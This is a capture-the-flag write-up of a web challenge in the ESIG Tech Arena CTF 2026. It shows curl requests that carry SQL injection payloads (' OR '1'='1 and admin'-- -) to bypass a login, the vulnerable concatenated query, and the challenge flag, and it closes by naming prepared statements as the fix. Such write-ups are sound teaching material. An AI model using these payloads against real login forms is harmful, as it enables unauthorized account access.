---
title: "ESIG Tech Arena CTF 2026: web-sqli"
description: "A classic authentication bypass with a SQL comment."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | ESIG Tech Arena CTF 2026 |
| **Category** | Web |
| **Team** | Chibrax2000 |
| **Points** | 100 |
| **Target** | `https://chal-19-web-sqli.ctf.esig.tg` |
| **Flag** | `ESIGctf{squ1_byp4ss_cl4ss1k}` |
| **Solved By** | **Dooom** |

---

## 1. Reconnaissance

The login page shows a classic form:

![The login form](/assets/img/posts/esig-tech-arena-2026/esig-web-sqli/image_16.png)
{: .shadow .rounded-10 }

A first request with guessed field names (`identifiant`, `mot_de_passe`) failed with a **405 Method Not Allowed** error, which incidentally revealed the real source of the form:

```html
<form method="POST">
Identifiant: <input name="user"><br>
Mot de passe: <input name="pass" type="password"><br>
<input type="submit" value="Se connecter">
</form>
```

-> The real parameters are **`user`** and **`pass`**, not the ones guessed at first.

## 2. Confirming the injection

Once the right field names were identified, we test a basic SQL injection in the `pass` field:

```bash
curl -X POST https://chal-19-web-sqli.ctf.esig.tg/login \
  -d "user=admin&pass=' OR '1'='1"
```

**Result:**

![Logged in as the first account in the table](/assets/img/posts/esig-tech-arena-2026/esig-web-sqli/image_17.png)
{: .shadow .rounded-10 }

```

Bienvenue, agent_dupont
Compte agent standard. Le flag est reserve a l'admin.
```

The injection works, but it logs us into the **first account in the table** (probably sorted by ID), not the admin specifically. The backend query is likely of the form:

```sql
SELECT * FROM users WHERE user='$user' AND pass='$pass'
```

With `OR '1'='1'`, the condition becomes always true on every row tested, so the engine returns the first match.

## 3. Targeting the admin account precisely

To reach the admin account specifically, we inject into the `user` field with a SQL comment that neutralizes the password check:

```bash
curl -X POST https://chal-19-web-sqli.ctf.esig.tg/login \
  -d "user=admin'-- -&pass=x"
```

**Query as interpreted server-side:**

```sql
SELECT * FROM users WHERE user='admin'-- -' AND pass='x'
```

The `--` (followed by a space or a character) comments out everything after it in the SQL query. The `AND pass='x'` clause is therefore never evaluated: only the `user='admin'` condition counts.

**Result:** successful login as admin -> the flag.

![Logged in as admin, flag obtained](/assets/img/posts/esig-tech-arena-2026/esig-web-sqli/image_18.png)
{: .shadow .rounded-10 }

## 4. Key takeaways

- **Always check the form source** before guessing parameter names; a 405/400 error can hide a simple naming mistake rather than a real block.
- **`OR '1'='1'`** is useful to confirm that an injection exists, but it targets no specific account: it returns the first matching row.
- **`user'--`** is the technique to prefer when targeting a precise account (here admin): it only neutralizes the password check, without depending on the row order in the database.
- The choice between `-`, `- -`, `#` (MySQL) depends on the DBMS and on whether a space is required after the comment.

The real fix is parameterized queries (prepared statements), which separate code from data so a value like `' OR '1'='1` can never change the query's structure.

## 5. Flag

```
ESIGctf{squ1_byp4ss_cl4ss1k}
```

---

*Challenge solved by **Dooom***
